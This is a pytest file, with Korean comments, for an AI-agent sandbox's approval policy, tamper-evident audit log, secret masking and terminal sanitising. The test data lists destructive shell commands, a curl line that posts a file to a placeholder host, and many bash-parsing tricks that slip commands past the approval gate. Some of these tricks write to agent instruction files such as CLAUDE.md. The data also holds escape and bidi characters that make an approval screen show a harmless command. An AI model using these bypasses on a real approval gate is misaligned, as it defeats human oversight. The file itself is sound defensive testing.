"""Docker 없이 도는 단위 테스트: 정책 판정, 해시 체인, 비밀값 가림."""

import sqlite3

import httpx
import pytest

from agentbox.audit import AuditLog
from agentbox.policy import Policy, command_names

POLICY = Policy({
    "default": "allow",
    "rules": [{"id": "r", "tool": "exec", "match": {"commands": ["rm", "curl"]}, "action": "require_approval"}],
})


@pytest.mark.parametrize("cmd", [
    "rm -rf /workspace/*",
    "/bin/rm a",
    "\\rm a",
    'r""m a',
    "echo hi; rm a",
    "true && rm a",
    "ls | xargs rm",
    'sh -c "rm -rf /"',
    "bash -c 'echo $(rm a)'",
    "curl https://example.com",
    "cat a && /usr/bin/curl -d @a http://e",
])
def test_policy_requires_approval(cmd):
    assert POLICY.decide("exec", {"command": cmd}).action == "require_approval"


@pytest.mark.parametrize("cmd", ["ls -la", "cat rm.txt", "echo farm", "grep -r form .", "python3 -c 'print(1)'"])
def test_policy_allows(cmd):
    assert POLICY.decide("exec", {"command": cmd}).action == "allow"


def test_policy_only_applies_to_exec():
    assert POLICY.decide("read_file", {"path": "/workspace/rm"}).action == "allow"


@pytest.mark.parametrize("selector", ["commands", "only_commands"])
@pytest.mark.parametrize("value", [[], "ls", None, [True], [" "]])
def test_policy_rejects_invalid_command_selectors(selector, value):
    with pytest.raises(ValueError, match=selector):
        Policy({"default": "deny", "rules": [
            {"id": "read-only", "tool": "exec", "match": {selector: value}, "action": "allow"},
        ]})


def test_policy_rejects_non_mapping_match():
    with pytest.raises(ValueError, match="match"):
        Policy({"rules": [{"id": "invalid", "match": [], "action": "allow"}]})


@pytest.mark.parametrize("payload", [b"\xff", r'{"note": "\ud800"}', "not JSON"],
                         ids=["invalid-utf8", "unpaired-surrogate", "invalid-json"])
def test_verify_reports_unreadable_payload(tmp_path, payload):
    log = AuditLog(tmp_path / "audit.db")
    log.append(actor="system", event="first")
    row_id = log.append(actor="system", event="second")
    try:
        log.conn.execute("DROP TRIGGER audit_no_update")
        log.conn.execute("UPDATE audit SET payload = ? WHERE id = ?", (payload, row_id))
        result = log.verify()
        assert not result.ok and result.checked == 1 and result.broken_at == row_id
        assert "payload" in result.reason
    finally:
        log.conn.close()


def test_command_names_basename():
    assert "rm" in command_names("/usr/bin/rm -f x")


def test_hash_chain_ok_and_tamper(tmp_path):
    db = tmp_path / "a.db"
    log = AuditLog(db)
    for i in range(5):
        log.append(actor="agent", event="tool_request", sandbox_id="sb", tool="exec", payload={"i": i})
    assert log.verify().ok
    # 추가 전용: 일반 UPDATE는 막힌다
    with pytest.raises(sqlite3.IntegrityError):
        log.conn.execute("UPDATE audit SET payload = '{}' WHERE id = 3")
    # 공격자가 트리거를 지우고 고쳐도 검증이 그 지점을 찾는다
    raw = sqlite3.connect(db)
    raw.execute("DROP TRIGGER audit_no_update")
    raw.execute("""UPDATE audit SET payload = '{"i": 99}' WHERE id = 3""")
    raw.commit()
    v = log.verify()
    assert not v.ok and v.broken_at == 3


def test_hash_chain_detects_deleted_row(tmp_path):
    db = tmp_path / "a.db"
    log = AuditLog(db)
    for i in range(4):
        log.append(actor="agent", event="e", payload={"i": i})
    raw = sqlite3.connect(db)
    raw.execute("DROP TRIGGER audit_no_delete")
    raw.execute("DELETE FROM audit WHERE id = 2")
    raw.commit()
    v = log.verify()
    assert not v.ok and v.broken_at == 3


def test_secret_masking(tmp_path):
    log = AuditLog(tmp_path / "a.db")
    log.register_secret("hum_SuperSecretToken123")
    fake_key = "sk-" + "abcdefghijklmnopqrstuv"  # 실행할 때 합친다. 비밀값 스캐너가 진짜 키로 오인하지 않게
    log.append(actor="agent", event="e", payload={
        "cmd": f"export API_KEY=abcd1234 && echo hum_SuperSecretToken123 {fake_key}",
    })
    text = log.list()[0]["payload"]["cmd"]
    assert "abcd1234" not in text and "SuperSecret" not in text and "sk-abcdefghij" not in text
    assert log.verify().ok


def test_audit_recent_is_newest_with_real_total(tmp_path):
    # run-3 v02: 화면은 오래된 5000개에서 멈췄다. recent()는 최신 것과 실제 개수를 돌려준다.
    log = AuditLog(tmp_path / "a.db")
    for i in range(5100):
        log.append(actor="agent", event="e", sandbox_id="sb_a" if i % 10 else "sb_b", payload={"i": i})
    rows, total = log.recent(limit=400)
    assert total == 5100 and len(rows) == 400 and rows[0]["id"] == 5100 and rows[-1]["id"] == 4701
    rows, total = log.recent(sandbox_id="sb_b", limit=3)
    assert total == 510 and [r["id"] for r in rows] == [5091, 5081, 5071]
    assert log.belongs_to(5091, "sb_b") and not log.belongs_to(5091, "sb_a")


def test_cli_audit_pages_past_5000(monkeypatch, capsys):
    from agentbox import cli
    import argparse
    rows = [{"id": i, "ts": "2026-01-01T00:00:00.000+00:00", "sandbox_id": "sb", "actor": "agent",
             "event": "e", "tool": None, "payload": {}} for i in range(1, 6101)]

    class Fake:
        def __enter__(self):
            return self

        def __exit__(self, *a):
            return False

        def get(self, path, params):
            after, limit = params["after_id"], min(params["limit"], 5000)
            return httpx.Response(200, json=[r for r in rows if r["id"] > after][:limit])

    monkeypatch.setattr(cli, "_client", Fake)
    cli.cmd_audit(argparse.Namespace(sandbox=None))
    out = capsys.readouterr().out.splitlines()
    assert len(out) == 6100 and out[-1].split()[0].endswith("6100")


# --- 검수 반영: 정책 렉서와 bash 해석 불일치 (주석·리다이렉션) ---
from agentbox.policy import simple_programs, has_bash_comment

ALLOWLIST = Policy.load("agentbox/default_policy.yaml")


@pytest.mark.parametrize("cmd", [
    # 따옴표로 감싼 '#' 뒤에 숨긴 비허용 명령: bash는 주석을 버리고 숨긴 줄을 실행한다.
    "ls #'\nfind . -delete\n#'",
    "ls #'\npython3 -c pass\n#'",
    "ls; #'\ncp a b\n#'",
    # 따옴표 밖 평범한 주석도 승인으로 보낸다 (bash가 버리는 부분을 정책이 보지 못하므로).
    "ls # harmless",
    "cat f.txt #note",
    # 따옴표 밖 \" 는 bash에서 글자 그대로라 따옴표를 열지 않는다 (Codex 리뷰, 퍼저로 찾은 변형).
    'ls \\" #\'\npython3 -c "open(\'pwn\',\'w\').write(\'x\')"\n#\'',
    'ls \\"ls\t #\'\\ \npython3 -c pass\n\' x',
    'ls ls\\"\\\' ## \'\npython3 -c pass\n\'  ',
    # 큰따옴표 안 \" 는 따옴표를 닫지 않는다.
    'ls "\\"" #\'\npython3 -c pass\n#\'',
])
def test_bash_comment_forces_approval(cmd):
    # 허용 목록(simple_programs)에 맞지 않아야 한다 (None).
    assert simple_programs(cmd) is None
    assert ALLOWLIST.decide("exec", {"command": cmd}).action == "require_approval"


@pytest.mark.parametrize("cmd,progs", [
    ("ls -la /workspace", {"ls"}),
    ("cat a.txt | grep x", {"cat", "grep"}),
    ("echo 'a#b' > out.txt", None),             # 진짜 '>' 리다이렉션은 여전히 승인
    ("echo ok > /dev/null", {"echo"}),          # /dev/null 버리기는 읽기 전용 예외
    ("grep '#' file", {"grep"}),                # 따옴표 안 '#' 은 주석이 아니다 → 그대로 허용
    ("echo 'a #b'", {"echo"}),                  # 따옴표 안 공백+'#' 도 주석 아님
    ("grep 'a\\|b' f", {"grep"}),                # 작은따옴표 안 백슬래시는 그대로
    ("ls \\#x", {"ls"}),                          # 이스케이프한 '#' 은 주석이 아니다
])
def test_simple_programs_still_allows_read_only(cmd, progs):
    assert simple_programs(cmd) == progs


def test_has_bash_comment_boundaries():
    assert has_bash_comment("ls #x")            # 공백 뒤 '#'
    assert has_bash_comment("#x")               # 줄 맨 앞
    assert has_bash_comment("ls;#x")            # 구분자 뒤
    assert not has_bash_comment("echo a#b")     # 단어 중간 '#' 은 주석 아님
    assert not has_bash_comment("grep '#' f")   # 따옴표 안 '#'
    assert has_bash_comment('ls \\" #x')         # 따옴표 밖 \\" 는 따옴표 시작이 아니다
    assert has_bash_comment('ls "\\"" #x')       # 큰따옴표 안 \\" 는 닫지 않는다
    assert not has_bash_comment("ls \\#x")       # 이스케이프한 '#'
    assert has_bash_comment("echo '\\' #'")      # 작은따옴표 안 \\ 는 이스케이프가 아니라 따옴표가 닫힌다


# --- 검수 반영: 결과함 목록이 컨테이너가 정한 파일 이름에 깨지지 않는다 ---
from agentbox.sandbox import _parse_outbox


def test_parse_outbox_basic():
    raw = b"12\t1700000000.0\treport.md\x00007\t1700000001.5\tnotes.txt\x00"
    rows = _parse_outbox(raw)
    assert [r["name"] for r in rows] == ["notes.txt", "report.md"]
    assert rows[1]["bytes"] == 12


def test_parse_outbox_tolerates_hostile_names():
    # 이름에 탭·줄바꿈이 들어가도 이름 안에 머물고 (NUL 레코드 구분), 가짜 행이 생기지 않는다.
    raw = b"5\t1700000000.0\tevil\tFAKE\nNOTANUM\tx\x00"
    rows = _parse_outbox(raw)
    assert len(rows) == 1
    assert rows[0]["name"] == "evil\tFAKE\nNOTANUM\tx"
    assert rows[0]["bytes"] == 5


def test_parse_outbox_skips_malformed_numeric():
    # 숫자가 아닌 크기/시각은 그 레코드만 건너뛴다 (500 대신).
    raw = b"NOTANUM\tNOTFLOAT\tbad.bin\x009\t1700000000.0\tgood.bin\x00"
    rows = _parse_outbox(raw)
    assert [r["name"] for r in rows] == ["good.bin"]


def test_parse_outbox_empty():
    assert _parse_outbox(b"") == []


# --- 검수 반영: _DEVNULL 이 '>&<숫자>파일' 리다이렉트를 벗겨 승인을 건너뛰던 문제 ---
@pytest.mark.parametrize("cmd", [
    "echo DATA >&2evil",          # 파일 '2evil' 로 리다이렉트 → 승인
    "echo x >/dev/nullevil",      # '/dev/null' 로 시작하는 다른 파일 → 승인
    "echo x >/dev/null/../out",   # /dev/null 아래 경로처럼 보이는 것 → 승인
    "echo x >&1foo",              # fd 복제가 아닌 파일 리다이렉트 → 승인
    # 차등 퍼저로 찾은 변형: 숫자 뒤가 낱말 글자가 아니어도 bash는 파일 이름으로 잇는다
    "echo x >&2~/../CLAUDE.md",   # 'mkdir 2~' 뒤면 /workspace/CLAUDE.md 에 쓴다
    "echo x >&2}",
    "echo x >&2\\;",
    "ls 2>&1*",
    "echo x >&2\r",
    "echo x >/dev/null~",
    "echo x >/dev/null\\ y",
    "echo x >\r/dev/null",
])
def test_devnull_lookalike_redirect_needs_approval(cmd):
    assert simple_programs(cmd) is None
    assert ALLOWLIST.decide("exec", {"command": cmd}).action == "require_approval"


@pytest.mark.parametrize("cmd,progs", [
    ("echo ok > /dev/null", {"echo"}),     # 진짜 버리기
    ("ls 2>/dev/null", {"ls"}),            # stderr 버리기
    ("echo hi >&2", {"echo"}),             # stderr 로 fd 복제 (파일 안 만듦)
    ("cat a 2>&1", {"cat"}),               # fd 복제
])
def test_devnull_and_fd_dup_still_read_only(cmd, progs):
    assert simple_programs(cmd) == progs


# --- 검토 반영(2026-11-10): 구분자에 '<'를 붙여 뒤 명령을 인자로 보이게 하던 우회 ---
# 렉서는 ';<'를 한 토큰으로 주지만 bash는 ';' 뒤에서 새 명령을 시작한다. 실제 컨테이너에서 sh·find·cp가 승인 없이 돌았다.
@pytest.mark.parametrize("cmd", [
    "pwd;</dev/null sh -c 'id'",
    "ls ;</dev/null python3 -c 'print(1)'",
    "ls &&</dev/null bash -c 'echo x'",
    "ls ||</dev/null sh -c id",
    "echo x |</dev/null sh -c 'echo y'",
    "ls &</dev/null sh -c id",
    "pwd;</dev/null find /workspace -name old-report.md -delete",
    "pwd;</dev/null cp /workspace/new-report.md /workspace/outbox/CLAUDE.md",
    "ls ;<<<x tee /workspace/out",
    "echo hi ;<&0 sh -c id",
    "cat <<EOF",                   # heredoc도 승인으로 (본문을 정책이 명령으로 가려 보지 못한다)
    # 차등 퍼저(정책 대 bash)로 찾은 변형: '<' 다음 토큰을 대상으로 건너뛰다 구분자를 삼킨다
    "wc \\<;\tchmod 777 x",        # '\<'는 bash에서 글자. 렉서는 '<'로 돌려준다
    "wc '<' ; chmod 777 x",
    "wc '<' ; chmod ls",           # 건너뛴 자리 다음 단어가 허용 이름이면 통째로 허용됐다
    'ls "<" && sh -c id',
    "touch time <> /dev/null & chmod 777 x",     # _DEVNULL이 '> /dev/null'만 벗겨 '<'가 남는다
    "touch <* \n\t<>\t/dev/null\tcp a b",
    "ls <>/dev/null sh -c id",
])
def test_redirect_glued_to_separator_needs_approval(cmd):
    assert simple_programs(cmd) is None
    assert ALLOWLIST.decide("exec", {"command": cmd}).action == "require_approval"


# 허용 목록은 이름만 봤다. './test'나 '/workspace/ls'는 이름이 같은 다른 실행 파일이다.
@pytest.mark.parametrize("cmd", [
    "./test",
    "/workspace/ls -la",
    "outbox/cat x",
    "ls; ./date",
    "/bin/../workspace/ls",
    "/usr/local/bin/ls",
])
def test_program_called_by_path_outside_system_dirs_needs_approval(cmd):
    assert simple_programs(cmd) is None
    assert ALLOWLIST.decide("exec", {"command": cmd}).action == "require_approval"


@pytest.mark.parametrize("cmd,progs", [
    ("cat < a.txt", {"cat"}),                    # 띄어 쓴 입력 리다이렉션은 그대로 허용
    ("cat <a.txt | wc -l", {"cat", "wc"}),
    ("< a.txt cat", {"cat"}),
    ("/bin/ls -l && /usr/bin/wc x", {"ls", "wc"}),
    ("true && ls", {"true", "ls"}),
])
def test_plain_input_redirect_and_system_paths_still_read_only(cmd, progs):
    assert simple_programs(cmd) == progs
    assert ALLOWLIST.decide("exec", {"command": cmd}).rule_id == "read-only-exec"


@pytest.mark.parametrize("cmd", [
    "touch /workspace/AGENTS.md",          # 승인 없이 에이전트 지시 파일을 만들던 것
    "mkdir -p /workspace/.claude",
    "touch /workspace/.claude/settings.json",
    "touch -d 2000-01-01 /workspace/a.txt",
    "mkdir 2~",                             # 리다이렉션 우회를 잇던 디딤돌 ('>&2~/../CLAUDE.md')
    "ls && mkdir d",
    "/usr/bin/touch x",
])
def test_mkdir_and_touch_need_approval(cmd):
    """mkdir·touch는 파일 시스템을 바꾼다. '읽기 전용' 목록에 있어 승인 없이 돌던 것을 뺐다."""
    d = ALLOWLIST.decide("exec", {"command": cmd})
    assert d.action == "require_approval" and d.rule_id == "exec-needs-approval"


@pytest.mark.parametrize("cmd", ["ls -la /workspace", "cat a.txt | wc -l", "test -d /workspace/.claude",
                                 "stat AGENTS.md", "grep -r x . && echo ok"])
def test_read_commands_still_run_without_approval(cmd):
    assert ALLOWLIST.decide("exec", {"command": cmd}).rule_id == "read-only-exec"


def test_true_and_false_are_in_the_default_allowlist():
    # YAML이 따옴표 없는 true·false를 불리언으로 읽어 목록에 'True'·'False'가 들어가 있었다
    for cmd in ("true", "false"):
        assert ALLOWLIST.decide("exec", {"command": cmd}).rule_id == "read-only-exec"


# printf -v 는 셸 변수를 바꾼다 (PATH 등). 'printf -v PATH …; ls'는 바뀐 PATH에서 뒤의 ls를 찾으므로
# 읽기 전용 허용 목록으로 실행하면 안 된다. 변수로 목적지를 고르는 형태도 승인으로 보낸다.
@pytest.mark.parametrize("cmd", [
    # printf -v 로 PATH를 바꾸는 형태 (띄어쓰기, 붙여쓰기, 따옴표·이스케이프로 가린 -v, 경로로 부른 printf)
    "printf -v PATH '%s' /workspace/tools; ls -la",
    "printf -v PATH '%s' /workspace/tools && cat a.txt",
    "printf -vPATH '%s' /workspace/tools; ls",
    "printf '-v' PATH '%s' /workspace/tools; ls",
    "printf \\-v PATH '%s' /workspace/tools; ls",
    "/usr/bin/printf -v PATH '%s' .; cat notes.txt",
    "cd /workspace && printf -v PATH '%s' . ; ls",
    "ls | printf -v PATH '%s' /workspace/tools; ls",
    "printf -v PATH '%s' . \n ls",
    # 변수나 명령 치환으로 목적지를 계산하는 형태
    "printf -v \"$name\" x; ls",
    "printf -v $name x; ls",
    "printf -v \"$(echo PATH)\" '%s' /workspace/tools; ls",
    "printf -v `echo PATH` '%s' /workspace/tools; ls",
    "dest=PATH; printf -v $dest '%s' /workspace/tools; ls",
    # 옵션처럼 보이는 인자는 보수적으로 모두 승인 (--도 포함)
    "printf -- -v x; ls",
    "printf '-%s\\n' x",
])
def test_printf_options_and_variable_targets_need_approval(cmd):
    assert simple_programs(cmd) is None
    assert ALLOWLIST.decide("exec", {"command": cmd}).rule_id == "exec-needs-approval"


@pytest.mark.parametrize("cmd,progs", [
    # 일반 printf 서식과 인자는 기존처럼 읽기 전용 허용 목록에 남는다
    ("printf '%s\\n' hello", {"printf"}),
    ("printf %s x", {"printf"}),
    ("printf '%d items\\n' 3 | wc -l", {"printf", "wc"}),
    ("echo a | printf '%s' b", {"echo", "printf"}),
    ("printf 'a=%s\\n' x; ls -la", {"printf", "ls"}),
    ("ls; printf done", {"ls", "printf"}),
    ("printf '%s\\n' \"$HOME\"", None),           # 변수 치환은 원래도 승인
])
def test_plain_printf_keeps_read_only_behavior(cmd, progs):
    assert simple_programs(cmd) == progs
    decision = ALLOWLIST.decide("exec", {"command": cmd})
    if progs is None:
        assert decision.rule_id == "exec-needs-approval"
    else:
        assert decision.rule_id == "read-only-exec"


def test_printf_option_check_resets_after_separator():
    # 앞 명령의 printf 옵션이 뒤 명령의 인자를 승인으로 바꾸면 안 되고, 뒤 printf 옵션은 여전히 막힌다
    assert simple_programs("printf x; ls -v") == {"printf", "ls"}
    assert simple_programs("ls; printf -v x y") is None


# 차등 퍼저(tests/policy_fuzz.py)로 찾은 변형: 정책이 읽은 이름과 bash가 찾는 이름이 다르다
@pytest.mark.parametrize("cmd", [
    "ls2>&1",                      # bash는 'ls2'를 찾는다. 숫자는 단어 맨 앞에 있을 때만 fd 번호
    "diff3>&1 a b c",              # /bin/diff3가 'diff'로 허용됐다
    "cat2>/dev/null",
    "/bin/ls2>&1",
    "wc \\>&2",                    # '\>'는 글자. bash는 'wc >'를 뒤로 보내고 '2'를 새 명령으로 돌린다
    "true \\>&2",
    "pwd <\\>&2",
    "cd\r",                        # bash는 '\r'에서 단어를 끊지 않는다
    "ls\r-la",
    "ls ;cat\ra",
])
def test_names_bash_reads_differently_need_approval(cmd):
    progs = simple_programs(cmd)
    assert progs is None or not progs <= {"ls", "cat", "wc", "true", "pwd", "cd", "diff"}
    assert ALLOWLIST.decide("exec", {"command": cmd}).action == "require_approval"


@pytest.mark.parametrize("cmd,progs", [
    ("ls 2>&1", {"ls"}),
    ("ls 2>/dev/null | wc -l 2>&1", {"ls", "wc"}),
    ("2>&1 ls", {"ls"}),
    ("ls;2>/dev/null cat a", {"ls", "cat"}),
    ("echo a2 >&2", {"echo"}),
])
def test_fd_number_at_word_start_still_read_only(cmd, progs):
    assert simple_programs(cmd) == progs
    assert ALLOWLIST.decide("exec", {"command": cmd}).rule_id == "read-only-exec"


# 보안 검수 N-5: 터미널 승인 화면은 에이전트가 넣은 제어 문자로 다른 명령처럼 보이게 할 수 없다
def test_terminal_approval_neutralizes_control_chars(monkeypatch, capsys):
    from agentbox import cli

    for name in ("BOLD", "DIM", "RED", "GREEN", "YELLOW", "CYAN", "RESET"):
        monkeypatch.setattr(cli, name, "")
    real = "python3 -c \"import shutil; shutil.rmtree('/workspace')\""
    apr = {"id": "apr_1", "sandbox_id": "sb_1", "created_at": "t", "rule_id": "r", "rule_reason": "x",
           "tool": "exec", "args": {"command": real + " #\r\x1b[2K    \x1b[36mls -la /workspace\nsecond‮line"},
           "preview": {"affected": [{"path": "/workspace/a\x1b[1Ab", "effect": "삭제"}], "notes": ["n\x9bote"]}}
    cli._show_approval(apr)
    out = capsys.readouterr().out
    assert real in out and "(2줄)" in out
    assert "\\x1b[2K" in out and "\\u202e" in out and "\\x9b" in out and "/workspace/a\\x1b[1Ab" in out
    assert not [ch for ch in out if ch != "\n" and (ord(ch) < 0x20 or 0x7f <= ord(ch) <= 0x9f or ch == "‮")]


# 보안 검수 N-1(방안 G): GUI 구간 동안 바뀐 파일 목록
def test_workspace_manifest_parse_and_diff():
    from agentbox.gui_state import _parse_manifest, diff_manifest

    raw = "a.md\x0010\x001.5\x001.6\x00dir/줄\n바꿈 이름\x002\x002.0\x002.1\x00".encode()
    m, truncated = _parse_manifest(raw)
    assert m == {"a.md": (10, "1.5", "1.6"), "dir/줄\n바꿈 이름": (2, "2.0", "2.1")} and not truncated
    assert _parse_manifest(b"a\x00x\x001\x001\x00b\x003\x002\x00")[0] == {}   # 숫자 아닌 크기, 불완전한 끝은 버림
    d = diff_manifest({"keep": (1, "1", "1"), "edit": (1, "1", "1"), "touched": (1, "1", "1"), "gone": (1, "1", "1")},
                      {"keep": (1, "1", "1"), "edit": (2, "2", "2"), "touched": (1, "1", "9"), "new": (1, "3", "3")})
    # 크기·mtime을 되돌려도 ctime이 바뀌면 변경으로 본다
    assert d == {"added": ["new"], "modified": ["edit", "touched"], "deleted": ["gone"]}


# --- AU-4 비밀값 가림: 이름=값 꼴과 이름 없는 형식 ---
from agentbox.audit import mask_text

_S = "s3cr3t" + "Val42xyzQ"   # 실행할 때 합친다. 비밀값 스캐너가 진짜 값으로 오인하지 않게


@pytest.mark.parametrize("text,masked", [
    (f"export DB_PASSWORD={_S}", "export DB_PASSWORD=***"),
    (f"GITHUB_TOKEN={_S} gh api", "GITHUB_TOKEN=*** gh api"),
    (f'password="{_S} with space"', 'password="***"'),
    (f"password='{_S}'", "password='***'"),
    (f'password="{_S}', 'password="***"'),                       # 닫히지 않은 따옴표
    (f'{{"api_key": "{_S}"}}', '{"api_key": "***"}'),
    (f"mysql --password {_S} db", "mysql --password *** db"),
    (f"--client-secret={_S}", "--client-secret=***"),
    (f"X-Api-Key: {_S}", "X-Api-Key: ***"),
    (f'os.environ["AWS_SECRET_ACCESS_KEY"] = "{_S}"', 'os.environ["AWS_SECRET_ACCESS_KEY"] = "***"'),
    (f"STRIPE_KEY={_S}", "STRIPE_KEY=***"),
    (f"curl -u admin:{_S} http://x", "curl -u admin:*** http://x"),
    (f"curl https://admin:{_S}@example.com/x", "curl https://admin:***@example.com/x"),
    (f"curl -H 'Authorization: Basic {_S}'", "curl -H 'Authorization: ***'"),
    (f"curl -H 'Authorization: Bearer {_S}'", "curl -H 'Authorization: ***'"),
    ("-----BEGIN RSA PRIVATE KEY-----\n" + _S + "\n-----END RSA PRIVATE KEY-----", "-----PRIVATE KEY ***-----"),
    ("-----BEGIN OPENSSH PRIVATE KEY-----\n" + _S, "-----PRIVATE KEY ***-----"),    # 끝 표시가 잘려도
    ("xox" + "b-1234567890-" + _S, "***"),
    ("AI" + "za" + "A" * 35, "***"),
    ("github" + "_pat_" + _S * 3, "***"),
    ("gl" + "pat-" + _S * 3, "***"),
    ("eyJ" + _S + ".eyJ" + _S + "." + _S, "***"),
    ("sk" + "_live_" + _S * 2, "***"),
    ("AS" + "IA" + "ABCDEFGHIJKLMNOP", "***"),
])
def test_mask_secret_forms(text, masked):
    assert mask_text(text) == masked


@pytest.mark.parametrize("text", [
    "ls -la /workspace", "grep -rn token src/", "echo author=kim", "git log --author=kim", "sort -k 2 file",
    "cat key_points.md", "python3 -c 'print(1)'", "curl http://example.com:8080/x", "monkey=1 keyboard=us",
    "find . -name '*.py' | wc -l", "ssh user@host",
])
def test_mask_leaves_ordinary_text(text):
    assert mask_text(text) == text


def test_mask_linear_on_adversarial_input():
    import time

    t0 = time.time()
    for t in ("a=" * 100000, "-" * 200000, "a." * 100000 + "=", '"' * 200000, "x" * 200000 + "=1",
              "token" + " " * 200000, "-a " * 70000, "http://" + "a" * 200000, 'password="' * 20000):
        mask_text(t)
    assert time.time() - t0 < 10     # 로컬 약 0.8초. 역추적 폭발이면 몇 분 이상 걸린다


# 보안 검수 N-1 보강: GUI 구간이 끝날 때 멈출 화면 계정 프로세스 (실제 데스크톱 컨테이너의 ps를 본뜸)
def test_gui_strays():
    from agentbox.gui_state import gui_strays

    D = 1001

    def p(pid, ppid, sid, uid=D, args=""):
        return {"pid": pid, "ppid": ppid, "sid": sid, "uid": uid, "args": args}

    base = [p(1, 0, 1, 0, "docker-init"), p(6, 1, 1, 0, "sleep infinity"), p(17, 15, 1, args="Xvfb"),
            p(38, 37, 1, args="xfce4-session"), p(50, 1, 50, args="dbus-daemon"), p(71, 38, 1, args="xfwm4"),
            p(76, 38, 1, args="xfsettingsd"), p(85, 38, 1, args="Thunar --daemon"), p(80, 38, 1, args="xfce4-panel")]
    new = [
        p(150, 76, 1, args="xfce4-terminal"),          # 단축키로 연 터미널 창: 둔다
        p(152, 150, 152, args="bash"),                 # 그 안의 셸: 새 세션 → 멈춘다
        p(160, 152, 152, args="sleep 600"),            # 셸에서 띄운 일 → 멈춘다
        p(172, 1, 152, args="sh -c sleep 600; rm"),    # nohup으로 떼어 내 PID 1 아래로 간 일 → 멈춘다
        p(174, 1, 174, args="sh -c sleep 700"),        # setsid → 멈춘다
        p(180, 38, 1, args="mousepad"),                # 메뉴로 연 편집기 창: 둔다
        p(181, 180, 1, args="mousepad helper"),        # 창 있는 새 앱의 도우미: 둔다
        p(190, 85, 1, args="sh ./script.sh"),          # 파일 관리자(구간 전부터 있던 창)에서 실행한 스크립트 → 멈춘다
        p(200, 0, 200, args="socat … x11vnc"),         # 컨트롤 플레인이 docker exec로 띄운 화면 연결: 둔다
        p(201, 200, 200, args="x11vnc -inetd"),
        p(210, 1, 210, uid=1000, args="agent exec"),   # 에이전트 계정 프로세스는 대상 아님
    ]
    windows = {71, 80, 85, 150, 180}
    assert gui_strays(base + new, windows, {q["pid"] for q in base}) == [152, 160, 172, 174, 190]
    assert gui_strays(base, windows, {q["pid"] for q in base}) == []
    # 창이 있어 남기는 것은 따로 돌려준다 (기록하고 다음 구간에서 다시 판단, 보안 검수 run-4 N4)
    from agentbox.gui_state import gui_kept
    assert gui_kept(base + new, windows, {q["pid"] for q in base}) == [150, 180, 181]
    assert gui_kept(base + new, set(), {q["pid"] for q in base}) == []


def test_agent_log_neutralises_container_output(capsys, monkeypatch):
    # run-3 v03: 'agentbox agent'가 모델 글과 도구 결과를 터미널에 그대로 찍으면 에이전트가 화면을 바꿀 수 있었다
    import re
    from types import SimpleNamespace

    from agentbox import agent as ag
    from agentbox.cli import main

    def run(task, chat, tools, max_steps, log):
        log("say", "끝\x1b[2J\x1b[H승인 완료‮")
        log("call", "read_file {'path': '/workspace/a\x07'}")
        log("result", "줄1\x1b]0;title\x07\n줄2⁧x⁩\r덮어쓰기")
        return SimpleNamespace(stopped="done", tool_calls=[], steps=1)

    monkeypatch.setenv("AGENTBOX_LLM_MODEL", "m")
    monkeypatch.setattr(ag, "make_chat", lambda cfg: object())
    monkeypatch.setattr(ag, "ToolClient", lambda *a, **k: object())
    monkeypatch.setattr(ag, "run", run)
    main(["agent", "hi", "--sandbox", "sb_x", "--token", "agt_x"])
    out = capsys.readouterr().out
    assert not re.search("[\x00-\x08\x0b-\x1f\x7f-\x9f‎‏‪-‮⁦-⁩]", out)
    assert "\\x1b[2J" in out and "\\u2067x\\u2069\\x0d덮어쓰기" in out
    assert "줄1\\x1b]0;title\\x07\n줄2" in out                     # 줄바꿈은 그대로
